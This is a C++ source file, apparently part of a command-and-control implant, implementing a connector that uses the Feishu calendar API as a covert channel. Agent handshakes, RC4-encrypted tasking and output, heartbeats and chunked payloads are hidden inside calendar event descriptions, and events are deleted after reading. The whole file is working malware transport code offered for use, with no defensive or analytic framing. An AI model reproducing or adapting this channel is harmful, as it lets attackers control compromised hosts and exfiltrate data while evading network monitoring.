		memcpy(body + bodyLen, "\"location\":{\"name\":\"", 20); bodyLen += 20;
		JsonAppendEscaped(body, sizeof(body), &bodyLen, locationName);
		memcpy(body + bodyLen, "\"}", 2); bodyLen += 2;
		hasField = TRUE;
	}

	if (hasField) body[bodyLen++] = ',';
	memcpy(body + bodyLen, "\"need_notification\":false", 25); bodyLen += 25;

	body[bodyLen++] = '}'; body[bodyLen] = 0;

	CHAR url[512];
	ApiWin->snprintf(url, sizeof(url),
		"https://open.feishu.cn/open-apis/calendar/v4/calendars/%s/events/%s", this->calendar_id, event_id);

	BYTE* response = NULL;
	ULONG responseSize = 0;
	BOOL result = HttpRequest(this->func, "PATCH", url, this->access_token, body, &response, &responseSize);
	if (response) func->LocalFree(response);

	if (!result) { FSCAL_DEBUG_LOG("PatchEvent: PATCH failed for %s", event_id); }
	return result;
}

BOOL ConnectorFSCal::DeleteEvent(const CHAR* event_id)
{
	FSCAL_DEBUG_LOG("DeleteEvent: event_id=%s", event_id ? event_id : "(null)");

	if (!event_id || StrLenA(event_id) == 0) return TRUE;

	CHAR url[512];
	ApiWin->snprintf(url, sizeof(url),
		"https://open.feishu.cn/open-apis/calendar/v4/calendars/%s/events/%s", this->calendar_id, event_id);

	BYTE* response = NULL;
	ULONG responseSize = 0;
	BOOL result = HttpRequest(this->func, "DELETE", url, this->access_token, NULL, &response, &responseSize);

	// Check if event already deleted: 403/193003 or 404/193001
	if (!result && response && responseSize > 0) {
		CHAR* codeCheck = JsonExtractString((CHAR*)response, "code", this->func);
		if (codeCheck) {
			if (StrCmpA(codeCheck, "193003") == 0 || StrCmpA(codeCheck, "193001") == 0) {
				FSCAL_DEBUG_LOG("DeleteEvent: event already deleted (code=%s), treating as success", codeCheck);
				result = TRUE;
			}
			func->LocalFree(codeCheck);
		}
	}

	if (response) func->LocalFree(response);
	if (!result) { FSCAL_WARN("DeleteEvent: DELETE failed for %s", event_id); }
	else { FSCAL_INFO("DeleteEvent: event %s deleted", event_id); }
	return result;
}

// ==================== Base64 ====================

CHAR* ConnectorFSCal::Base64Encode(const BYTE* data, ULONG size)
{
	if (size == 0) {
		CHAR* out = (CHAR*)func->LocalAlloc(LPTR, 1);
		if (out) out[0] = 0;
		return out;
	}
	return b64_encode(data, size);
}

BYTE* ConnectorFSCal::Base64Decode(const CHAR* encoded, ULONG* out_size)
{
	if (!encoded) { *out_size = 0; return NULL; }
	int decodedSize = b64_decoded_size(encoded);
	if (decodedSize <= 0) { *out_size = 0; return NULL; }
	BYTE* decoded = (BYTE*)func->LocalAlloc(LPTR, decodedSize + 1);
	if (!decoded) { *out_size = 0; return NULL; }
	int ok = b64_decode(encoded, decoded, decodedSize);
	if (!ok) { func->LocalFree(decoded); *out_size = 0; return NULL; }
	*out_size = decodedSize;
	return decoded;
}

// ==================== Message Helpers ====================

ULONG ConnectorFSCal::CountDelimiters(const CHAR* str)
{
	if (!str) return 0;
	ULONG count = 0;
	const CHAR* ptr = str;
	while ((ptr = StrStrA(ptr, MESSAGE_DELIMITER)) != NULL) { count++; ptr += 2; }
	return count;
}

CHAR* ConnectorFSCal::RetrieveMessage(const CHAR* description, ULONG index)
{
	if (!description) return NULL;
	ULONG currentIndex = 0;
	const CHAR* start = description;
	const CHAR* end = NULL;

	while (currentIndex <= index) {
		end = StrStrA(start, MESSAGE_DELIMITER);
		if (!end) {
			if (currentIndex == index && *start) {
				ULONG len = StrLenA(start);
				CHAR* msg = (CHAR*)func->LocalAlloc(LPTR, len + 1);
				memcpy(msg, start, len); msg[len] = 0;
				return msg;
			}
			return NULL;
		}
		if (currentIndex == index) {
			ULONG msgLen = (ULONG)(end - start);
			CHAR* msg = (CHAR*)func->LocalAlloc(LPTR, msgLen + 1);
			memcpy(msg, start, msgLen); msg[msgLen] = 0;
			return msg;
		}
		start = end + 2; currentIndex++;
	}
	return NULL;
}

// ==================== Handshake ====================

BOOL ConnectorFSCal::DoHandshake()
{
	FSCAL_INFO("DoHandshake: ========== Starting handshake ==========");

	// Create client_channel event
	CHAR summary[128];
	int summaryLen = ApiWin->snprintf(summary, sizeof(summary), "client_channel_%s", this->agent_id_hex);

	FSCAL_INFO("DoHandshake: creating client_channel: %s", summary);
	if (!CreateEvent(summary, "", "", &this->client_channel_id)) {
		FSCAL_ERROR("DoHandshake: failed to create client_channel");
		return FALSE;
	}
	FSCAL_INFO("DoHandshake: client_channel created: %s", this->client_channel_id);

	// Create hello event with beat data
	summaryLen = ApiWin->snprintf(summary, sizeof(summary), "hello_%s", this->agent_id_hex);

	FSCAL_INFO("DoHandshake: creating hello event: %s (beat=%d bytes)", summary, this->beat_data_size);
	CHAR* encoded_beat = Base64Encode(this->beat_data, this->beat_data_size);
	if (!encoded_beat) { FSCAL_ERROR("DoHandshake: failed to base64-encode beat"); return FALSE; }

	BOOL result = CreateEvent(summary, encoded_beat, this->client_channel_id, &this->client_hello_id);
	func->LocalFree(encoded_beat);

	if (!result) { FSCAL_ERROR("DoHandshake: failed to create hello event"); return FALSE; }
	FSCAL_INFO("DoHandshake: hello event created: %s", this->client_hello_id);

	// Wait for server hello
	FSCAL_INFO("DoHandshake: waiting for server hello (timeout=%ds, poll=%ds)...", this->recv_timeout, this->poll_interval);
	return CheckServerHello();
}

BOOL ConnectorFSCal::CheckServerHello()
{
	CHAR expected_summary[128];
	ApiWin->snprintf(expected_summary, sizeof(expected_summary), "server_%s", this->agent_id_hex);

	FSCAL_INFO("CheckServerHello: looking for '%s' or server_channel in hello.location...", expected_summary);

	ULONG attempts = this->recv_timeout / this->poll_interval;
	if (attempts == 0) attempts = 1;

	for (ULONG i = 0; i < attempts; i++) {
		FSCAL_DEBUG_LOG("CheckServerHello: attempt %d/%d", i+1, attempts);

		// Fast path: get own hello event, check if location changed
		if (this->client_hello_id) {
			CHAR* helloDesc = NULL;
			CHAR* helloLoc = NULL;
			CHAR* helloStatus = NULL;
			if (GetEvent(this->client_hello_id, &helloDesc, &helloLoc, &helloStatus)) {
				FSCAL_DEBUG_LOG("CheckServerHello: hello location=%s", helloLoc ? helloLoc : "(null)");
				if (helloLoc && StrLenA(helloLoc) > 0 && (!this->client_channel_id || StrCmpA(helloLoc, this->client_channel_id) != 0)) {
					this->server_channel_id = helloLoc; helloLoc = NULL;
					FSCAL_INFO("CheckServerHello: server_channel_id from hello.location=%s", this->server_channel_id);
					if (helloDesc) func->LocalFree(helloDesc);
					if (helloStatus) func->LocalFree(helloStatus);
					return TRUE;
				}
			}
			if (helloDesc) func->LocalFree(helloDesc);
			if (helloLoc) func->LocalFree(helloLoc);
			if (helloStatus) func->LocalFree(helloStatus);
		}

		// Fallback: search for server_{agent_id} event
		CHAR** event_ids = NULL;
		CHAR** summaries = NULL;
		CHAR** location_names = NULL;
		ULONG count = 0;

		if (SearchEvents(expected_summary, &event_ids, &summaries, &location_names, &count)) {
			FSCAL_DEBUG_LOG("CheckServerHello: search returned %d events on attempt %d", count, i+1);

			for (ULONG j = 0; j < count; j++) {
				if (summaries[j] && StrCmpA(summaries[j], expected_summary) == 0) {
					FSCAL_INFO("CheckServerHello: FOUND server hello on attempt %d! event_id=%s", i+1, event_ids[j]);

					this->server_hello_id = (CHAR*)func->LocalAlloc(LPTR, StrLenA(event_ids[j]) + 1);
					memcpy(this->server_hello_id, event_ids[j], StrLenA(event_ids[j]) + 1);

					if (location_names[j] && StrLenA(location_names[j]) > 0) {
						this->server_channel_id = (CHAR*)func->LocalAlloc(LPTR, StrLenA(location_names[j]) + 1);
						memcpy(this->server_channel_id, location_names[j], StrLenA(location_names[j]) + 1);
						FSCAL_INFO("CheckServerHello: server_channel_id=%s", this->server_channel_id);
					}

					// Cleanup
					for (ULONG k = 0; k < count; k++) {
						if (event_ids[k]) func->LocalFree(event_ids[k]);
						if (summaries[k]) func->LocalFree(summaries[k]);
						if (location_names[k]) func->LocalFree(location_names[k]);
					}
					func->LocalFree(event_ids); func->LocalFree(summaries); func->LocalFree(location_names);

					return (this->server_channel_id != NULL);
				}
			}
			for (ULONG k = 0; k < count; k++) {
				if (event_ids[k]) func->LocalFree(event_ids[k]);
				if (summaries[k]) func->LocalFree(summaries[k]);
				if (location_names[k]) func->LocalFree(location_names[k]);
			}
			func->LocalFree(event_ids); func->LocalFree(summaries); func->LocalFree(location_names);
		}

		::Sleep(this->poll_interval * 1000);
	}

	FSCAL_ERROR("CheckServerHello: TIMEOUT after %d attempts", attempts);
	return FALSE;
}

BOOL ConnectorFSCal::SearchEvents(const CHAR* query, CHAR*** out_event_ids, CHAR*** out_summaries, CHAR*** out_location_names, ULONG* out_count)
{
	// Build body: {"query":"..."}
	CHAR body[512];
	ULONG bodyLen = 0;
	body[bodyLen++] = '{';
	memcpy(body + bodyLen, "\"query\":\"", 9); bodyLen += 9;
	JsonAppendEscaped(body, sizeof(body), &bodyLen, query);
	body[bodyLen++] = '"'; body[bodyLen++] = '}'; body[bodyLen] = 0;

	CHAR url[512];
	ApiWin->snprintf(url, sizeof(url),
		"https://open.feishu.cn/open-apis/calendar/v4/calendars/%s/events/search?page_size=50", this->calendar_id);

	BYTE* response = NULL;
	ULONG responseSize = 0;
	if (!HttpRequest(this->func, "POST", url, this->access_token, body, &response, &responseSize)) return FALSE;
	if (!response || responseSize == 0) return FALSE;

	BYTE* nullResp = (BYTE*)func->LocalAlloc(0, responseSize + 1);
	if (!nullResp) { func->LocalFree(response); return FALSE; }
	memcpy(nullResp, response, responseSize); nullResp[responseSize] = 0;
	func->LocalFree(response);

	// Parse items array
	CHAR** eIds = (CHAR**)func->LocalAlloc(LPTR, sizeof(CHAR*) * 100);
	CHAR** sUms = (CHAR**)func->LocalAlloc(LPTR, sizeof(CHAR*) * 100);
	CHAR** lNms = (CHAR**)func->LocalAlloc(LPTR, sizeof(CHAR*) * 100);
	ULONG cnt = 0;

	CHAR* ptr = (CHAR*)nullResp;
	while (cnt < 100 && (ptr = StrStrA(ptr, "\"event_id\"")) != NULL) {
		CHAR* eventId = JsonExtractStringInRange(ptr, ptr + 1024, "event_id", this->func);
		CHAR* summary = JsonExtractStringInRange(ptr, ptr + 1024, "summary", this->func);

		// location name is inside "location":{"name":"..."}
		CHAR* locName = NULL;
		CHAR* locPtr = StrStrA(ptr, "\"location\"");
		if (locPtr && locPtr < ptr + 1024) {
			locName = JsonExtractStringInRange(locPtr, locPtr + 512, "name", this->func);
		}

		if (eventId) {
			eIds[cnt] = eventId;
			sUms[cnt] = summary;
			lNms[cnt] = locName;
			cnt++;
		} else {
			if (summary) func->LocalFree(summary);
			if (locName) func->LocalFree(locName);
		}
		ptr += 10;
	}

	func->LocalFree(nullResp);
	*out_event_ids = eIds;
	*out_summaries = sUms;
	*out_location_names = lNms;
	*out_count = cnt;

	return TRUE;
}

// ==================== Connection Lifecycle ====================

BOOL ConnectorFSCal::WaitForConnection()
{
	FSCAL_INFO("WaitForConnection: called, connected=%d", this->connected);

	if (this->connected) return TRUE;

	// Validate agent
	if (!this->agent || !this->agent->info) {
		FSCAL_ERROR("WaitForConnection: agent info is NULL");
		return FALSE;
	}
	if (!this->app_id || !this->app_secret) {
		FSCAL_ERROR("WaitForConnection: no app credentials");
		return FALSE;
	}

	// Get token
	if (!RefreshToken()) { FSCAL_ERROR("WaitForConnection: RefreshToken failed"); return FALSE; }

	// Retry calendar resolution until found (Listener creates it)
	ULONG calAttempts = 30; // ~90s at 3s poll
	for (ULONG i = 0; i < calAttempts; i++) {
		if (ResolveCalendar()) break;
		FSCAL_DEBUG_LOG("WaitForConnection: calendar not found, retrying (%d/%d)...", i+1, calAttempts);
		::Sleep(this->poll_interval * 1000);
	}
	if (!this->calendar_id) { FSCAL_ERROR("WaitForConnection: failed to resolve calendar after %d attempts", calAttempts); return FALSE; }

	// Handshake
	if (!DoHandshake()) { FSCAL_ERROR("WaitForConnection: DoHandshake failed"); return FALSE; }

	this->connected = TRUE;
	FSCAL_INFO("WaitForConnection: CONNECTED! agent=%s", this->agent_id_hex);
	return TRUE;
}

BOOL ConnectorFSCal::IsConnected() { return this->connected; }

void ConnectorFSCal::Disconnect()
{
	FSCAL_INFO("Disconnect: called, connected=%d", this->connected);

	if (this->client_hello_id) { DeleteEvent(this->client_hello_id); }
	if (this->client_channel_id) { DeleteEvent(this->client_channel_id); }

	this->connected = FALSE;
	FSCAL_INFO("Disconnect: complete");
}

// ==================== Exchange ====================

void ConnectorFSCal::Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey)
{
	FSCAL_DEBUG_LOG("Exchange: called with plainData=%d bytes", plainSize);

	if (plainSize > 0) {
		FSCAL_DEBUG_LOG("Exchange: encrypting and sending %d bytes...", plainSize);
		EncryptRC4(plainData, plainSize, sessionKey, 16);
		if (!SendData(plainData, plainSize)) {
			FSCAL_ERROR("Exchange: SendData FAILED");
		}
	} else {
		FSCAL_DEBUG_LOG("Exchange: sending empty heartbeat...");
		if (!SendData(NULL, 0)) {
			FSCAL_ERROR("Exchange: empty heartbeat SendData FAILED");
		}
	}

	FSCAL_DEBUG_LOG("Exchange: receiving data...");
	RecvDataInternal();
	if (this->recv_size_val > 0 && this->recv_buffer) {
		FSCAL_DEBUG_LOG("Exchange: decrypting received %d bytes...", this->recv_size_val);
		DecryptRC4(this->recv_buffer, this->recv_size_val, sessionKey, 16);
	}
}

BYTE* ConnectorFSCal::RecvData() { return this->recv_buffer; }
int ConnectorFSCal::RecvSize() { return this->recv_size_val; }

void ConnectorFSCal::RecvClear()
{
	if (this->recv_buffer) { func->LocalFree(this->recv_buffer); this->recv_buffer = NULL; }
	this->recv_size_val = 0;
}

void ConnectorFSCal::Sleep(HANDLE wakeupEvent, ULONG workingSleep, ULONG sleepDelay, ULONG jitter, BOOL hasOutput)
{
	ULONG actualSleep = this->poll_interval * 1000;
	if (wakeupEvent) WaitForSingleObject(wakeupEvent, actualSleep);
	else ::Sleep(actualSleep);
}

void ConnectorFSCal::CloseConnector()
{
	FSCAL_INFO("CloseConnector: called");
	Disconnect();
	FSCAL_INFO("CloseConnector: complete");
}

// ==================== SendData ====================

BOOL ConnectorFSCal::SendData(const BYTE* data, ULONG size)
{
	FSCAL_DEBUG_LOG("SendData: sending %d bytes, client_channel=%s", size,
		this->client_channel_id ? this->client_channel_id : "(null)");

	if (!this->client_channel_id) { FSCAL_ERROR("SendData: no client_channel_id"); return FALSE; }

	CHAR* description = NULL;
	CHAR* locationName = NULL;
	CHAR* status = NULL;

	if (!GetEvent(this->client_channel_id, &description, &locationName, &status)) {
		FSCAL_ERROR("SendData: failed to get client_channel %s", this->client_channel_id);
		return FALSE;
	}
	if (status) func->LocalFree(status);

	// Encode data
	CHAR* encoded = Base64Encode(data, size);
	if (!encoded) {
		FSCAL_ERROR("SendData: failed to base64-encode %d bytes", size);
		if (description) func->LocalFree(description);
		if (locationName) func->LocalFree(locationName);
		return FALSE;
	}

	ULONG descLen = description ? StrLenA(description) : 0;
	ULONG encLen = StrLenA(encoded);
	ULONG msgTotalLen = encLen + 2; // 2 = strlen("##")

	// Check if oversized
	if (msgTotalLen >= this->max_event_length) {
		FSCAL_INFO("SendData: oversized message (%d chars), chunking...", msgTotalLen);
		BOOL result = SendDataChunked(encoded, encLen, description);
		func->LocalFree(encoded);
		if (description) func->LocalFree(description);
		if (locationName) func->LocalFree(locationName);
		return result;
	}

	ULONG newLen = descLen + msgTotalLen;
	BOOL result = FALSE;

	if (newLen >= this->max_event_length) {
		FSCAL_INFO("SendData: channel FULL, rotating...");

		CHAR newSummary[128];
		ApiWin->snprintf(newSummary, sizeof(newSummary), "client_channel_%s", this->agent_id_hex);

		CHAR* newDesc = (CHAR*)func->LocalAlloc(LPTR, encLen + 3);
		memcpy(newDesc, encoded, encLen);
		memcpy(newDesc + encLen, MESSAGE_DELIMITER, 2);
		newDesc[encLen + 2] = 0;

		CHAR* newChannelId = NULL;
		if (CreateEvent(newSummary, newDesc, "", &newChannelId)) {
			result = PatchEvent(this->client_channel_id, description ? description : "", newChannelId);
			if (result) {
				func->LocalFree(this->client_channel_id);
				this->client_channel_id = newChannelId;
				FSCAL_INFO("SendData: channel switched: %s", newChannelId);
			} else {
				func->LocalFree(newChannelId);
			}
		}
		func->LocalFree(newDesc);
	} else {
		// Append
		CHAR* newDesc = (CHAR*)func->LocalAlloc(LPTR, newLen + 1);
		ULONG offset = 0;
		if (description) { memcpy(newDesc, description, descLen); offset = descLen; }
		memcpy(newDesc + offset, encoded, encLen); offset += encLen;
		memcpy(newDesc + offset, MESSAGE_DELIMITER, 2); offset += 2;
		newDesc[offset] = 0;

		result = PatchEvent(this->client_channel_id, newDesc, "");
		func->LocalFree(newDesc);
	}

	func->LocalFree(encoded);
	if (description) func->LocalFree(description);
	if (locationName) func->LocalFree(locationName);
	return result;
}

BOOL ConnectorFSCal::SendDataChunked(const CHAR* encoded, ULONG encLen, const CHAR* existingDesc)
{
	ULONG maxChunk = this->max_event_length - 1;
	if (maxChunk < 4) { FSCAL_ERROR("SendDataChunked: max_event_length too small"); return FALSE; }

	FSCAL_INFO("SendDataChunked: splitting %d chars into chunks of %d", encLen, maxChunk);

	CHAR newSummary[128];
	ApiWin->snprintf(newSummary, sizeof(newSummary), "client_channel_%s", this->agent_id_hex);

	CHAR* prevChannelId = NULL;
	CHAR* prevChunkDesc = NULL;
	CHAR* firstChannelId = NULL;
	ULONG offset = 0;

	while (offset < encLen) {
		ULONG chunkSize = (encLen - offset) > maxChunk ? maxChunk : (encLen - offset);
		BOOL isLast = (offset + chunkSize >= encLen);

		ULONG descLen = chunkSize + (isLast ? 2 : 0);
		CHAR* desc = (CHAR*)func->LocalAlloc(LPTR, descLen + 1);
		if (!desc) {
			if (prevChannelId) func->LocalFree(prevChannelId);
			if (prevChunkDesc) func->LocalFree(prevChunkDesc);
			return FALSE;
		}
		memcpy(desc, encoded + offset, chunkSize);
		if (isLast) memcpy(desc + chunkSize, MESSAGE_DELIMITER, 2);
		desc[descLen] = 0;

		CHAR* newChannelId = NULL;
		if (!CreateEvent(newSummary, desc, "", &newChannelId)) {
			FSCAL_ERROR("SendDataChunked: failed to create chunk (offset=%d)", offset);
			func->LocalFree(desc);
			if (prevChannelId) func->LocalFree(prevChannelId);
			if (prevChunkDesc) func->LocalFree(prevChunkDesc);
			return FALSE;
		}

		if (prevChannelId && prevChunkDesc) {
			PatchEvent(prevChannelId, prevChunkDesc, newChannelId);
			func->LocalFree(prevChannelId); func->LocalFree(prevChunkDesc);
		}
		if (!firstChannelId) firstChannelId = newChannelId;

		prevChannelId = newChannelId;
		prevChunkDesc = desc;
		offset += chunkSize;
	}

	// Link old channel to first chunk
	if (this->client_channel_id && firstChannelId) {
		PatchEvent(this->client_channel_id, existingDesc ? existingDesc : "", firstChannelId);
		func->LocalFree(this->client_channel_id);
	}

	this->client_channel_id = prevChannelId;
	FSCAL_INFO("SendDataChunked: complete, active=%s", prevChannelId);
	return TRUE;
}

// ==================== RecvData ====================

BOOL ConnectorFSCal::RecvDataInternal()
{
	FSCAL_DEBUG_LOG("RecvDataInternal: checking server_channel=%s, read_index=%d",
		this->server_channel_id ? this->server_channel_id : "(null)", this->read_index);

	if (!this->server_channel_id) { return FALSE; }

	CHAR* description = NULL;
	CHAR* locationName = NULL;
	CHAR* status = NULL;

	if (!GetEvent(this->server_channel_id, &description, &locationName, &status)) {
		return FALSE;
	}
	if (status) func->LocalFree(status);

	BOOL hasData = FALSE;

	if (description) {
		ULONG msg_count = CountDelimiters(description);
		FSCAL_DEBUG_LOG("RecvDataInternal: msg_count=%d, read_index=%d", msg_count, this->read_index);

		if (msg_count > this->read_index) {
			CHAR* encoded = RetrieveMessage(description, this->read_index);
			if (encoded) {
				if (StrLenA(encoded) == 0) {
					// Empty heartbeat
					if (this->recv_buffer) func->LocalFree(this->recv_buffer);
					this->recv_buffer = NULL;
					this->recv_size_val = 0;
					this->read_index++;
					hasData = TRUE;
					FSCAL_DEBUG_LOG("RecvDataInternal: empty heartbeat");
				} else {
					ULONG decoded_size = 0;
					BYTE* decoded = Base64Decode(encoded, &decoded_size);
					if (decoded && decoded_size > 0) {
						if (this->recv_buffer) func->LocalFree(this->recv_buffer);
						this->recv_buffer = decoded;
						this->recv_size_val = decoded_size;
						this->read_index++;
						hasData = TRUE;
						FSCAL_INFO("RecvDataInternal: decoded %d bytes from message #%d", decoded_size, this->read_index-1);
					}
				}
				func->LocalFree(encoded);
			}
		} else if (msg_count == 0 && StrLenA(description) > 0 && locationName && StrLenA(locationName) > 0) {
			// Partial chunk
			FSCAL_INFO("RecvDataInternal: partial chunk detected, accumulating...");
			func->LocalFree(locationName); locationName = NULL;
			func->LocalFree(description); description = NULL;
			if (RecvAccumulatePartial()) hasData = TRUE;
		}
		func->LocalFree(description);
	}

	// Chain follow
	if (!hasData && locationName && StrLenA(locationName) > 0) {
		FSCAL_INFO("RecvDataInternal: switching to next server_channel: %s", locationName);
		DeleteEvent(this->server_channel_id);
		func->LocalFree(this->server_channel_id);
		this->server_channel_id = locationName; locationName = NULL;
		this->read_index = 0;
		return RecvDataInternal();
	}

	if (locationName) func->LocalFree(locationName);
	return hasData;
}

BOOL ConnectorFSCal::RecvAccumulatePartial()
{
	CHAR* locationName = NULL;
	CHAR* desc = NULL;
	CHAR* status = NULL;

	if (!GetEvent(this->server_channel_id, &desc, &locationName, &status)) return FALSE;
	if (status) func->LocalFree(status);

	ULONG accumCap = StrLenA(desc) + 4096;
	CHAR* accumulated = (CHAR*)func->LocalAlloc(LPTR, accumCap + 1);
	if (!accumulated) { if (desc) func->LocalFree(desc); if (locationName) func->LocalFree(locationName); return FALSE; }
	ULONG accumLen = StrLenA(desc);
	memcpy(accumulated, desc, accumLen);
	func->LocalFree(desc); desc = NULL;

	CHAR* firstChannelId = (CHAR*)func->LocalAlloc(LPTR, StrLenA(this->server_channel_id) + 1);
	memcpy(firstChannelId, this->server_channel_id, StrLenA(this->server_channel_id) + 1);

	CHAR* currentLoc = locationName; locationName = NULL;

	while (currentLoc && StrLenA(currentLoc) > 0) {
		CHAR* nextDesc = NULL;
		CHAR* nextLoc = NULL;
		CHAR* nextStatus = NULL;

		if (!GetEvent(currentLoc, &nextDesc, &nextLoc, &nextStatus)) {
			func->LocalFree(accumulated); func->LocalFree(firstChannelId); func->LocalFree(currentLoc);
			return FALSE;
		}
		if (nextStatus) func->LocalFree(nextStatus);

		ULONG nextLen = nextDesc ? StrLenA(nextDesc) : 0;
		if (accumLen + nextLen > accumCap) {
			accumCap = accumLen + nextLen + 4096;
			CHAR* newAccum = (CHAR*)func->LocalAlloc(LPTR, accumCap + 1);
			if (!newAccum) {
				if (nextDesc) func->LocalFree(nextDesc); if (nextLoc) func->LocalFree(nextLoc);
				func->LocalFree(accumulated); func->LocalFree(firstChannelId); func->LocalFree(currentLoc);
				return FALSE;
			}
			memcpy(newAccum, accumulated, accumLen); func->LocalFree(accumulated); accumulated = newAccum;
		}
		if (nextDesc) { memcpy(accumulated + accumLen, nextDesc, nextLen); accumLen += nextLen; func->LocalFree(nextDesc); }
		accumulated[accumLen] = 0;

		CHAR* delimPos = StrStrA(accumulated, MESSAGE_DELIMITER);
		if (delimPos) {
			ULONG encodedLen = (ULONG)(delimPos - accumulated);
			ULONG restLen = accumLen - encodedLen - 2;

			CHAR* encoded = (CHAR*)func->LocalAlloc(LPTR, encodedLen + 1);
			memcpy(encoded, accumulated, encodedLen); encoded[encodedLen] = 0;

			ULONG decodedSize = 0;
			BYTE* decoded = Base64Decode(encoded, &decodedSize);
			func->LocalFree(encoded);

			if (!decoded || decodedSize == 0) {
				func->LocalFree(accumulated); func->LocalFree(firstChannelId); func->LocalFree(currentLoc);
				if (nextLoc) func->LocalFree(nextLoc); return FALSE;
			}

			CHAR* rest = NULL;
			if (restLen > 0) {
				rest = (CHAR*)func->LocalAlloc(LPTR, restLen + 1);
				if (!rest) {
					func->LocalFree(decoded); func->LocalFree(accumulated);
					func->LocalFree(firstChannelId); func->LocalFree(currentLoc);
					if (nextLoc) func->LocalFree(nextLoc); return FALSE;
				}
				memcpy(rest, accumulated + encodedLen + 2, restLen); rest[restLen] = 0;
			}
			if (!PatchEvent(currentLoc, rest ? rest : "", nextLoc ? nextLoc : "")) {
				if (rest) func->LocalFree(rest);
				func->LocalFree(decoded); func->LocalFree(accumulated);
				func->LocalFree(firstChannelId); func->LocalFree(currentLoc);
				if (nextLoc) func->LocalFree(nextLoc); return FALSE;
			}
			if (rest) func->LocalFree(rest);

			DeleteEvent(firstChannelId); func->LocalFree(firstChannelId);
			func->LocalFree(this->server_channel_id);
			this->server_channel_id = currentLoc; currentLoc = NULL;
			this->read_index = 0;

			if (this->recv_buffer) func->LocalFree(this->recv_buffer);
			this->recv_buffer = decoded;
			this->recv_size_val = decodedSize;

			FSCAL_INFO("RecvAccumulatePartial: reassembled %d chars -> %d bytes", encodedLen, decodedSize);
			func->LocalFree(accumulated);
			if (nextLoc) func->LocalFree(nextLoc);
			return TRUE;
		}

		func->LocalFree(currentLoc); currentLoc = nextLoc; nextLoc = NULL;
	}

	FSCAL_WARN("RecvAccumulatePartial: reached end of chain without delimiter");
	func->LocalFree(accumulated); func->LocalFree(firstChannelId);
	if (currentLoc) func->LocalFree(currentLoc);
	return FALSE;
}

// ==================== Chunk State ====================

void ConnectorFSCal::ResetChunkState()
{
	if (this->chunk_parts) {
		for (ULONG i = 0; i < this->chunk_total; i++) {
			if (this->chunk_parts[i]) func->LocalFree(this->chunk_parts[i]);
		}
		func->LocalFree(this->chunk_parts); this->chunk_parts = NULL;
	}
	if (this->chunk_part_sizes) { func->LocalFree(this->chunk_part_sizes); this->chunk_part_sizes = NULL; }
	if (this->chunk_event_ids) {
		for (ULONG i = 0; i < this->chunk_total; i++) {
			if (this->chunk_event_ids[i]) func->LocalFree(this->chunk_event_ids[i]);
		}
		func->LocalFree(this->chunk_event_ids); this->chunk_event_ids = NULL;
	}
	if (this->chunk_msg_id) { func->LocalFree(this->chunk_msg_id); this->chunk_msg_id = NULL; }
	this->chunk_total = 0;
	this->chunk_count = 0;
}
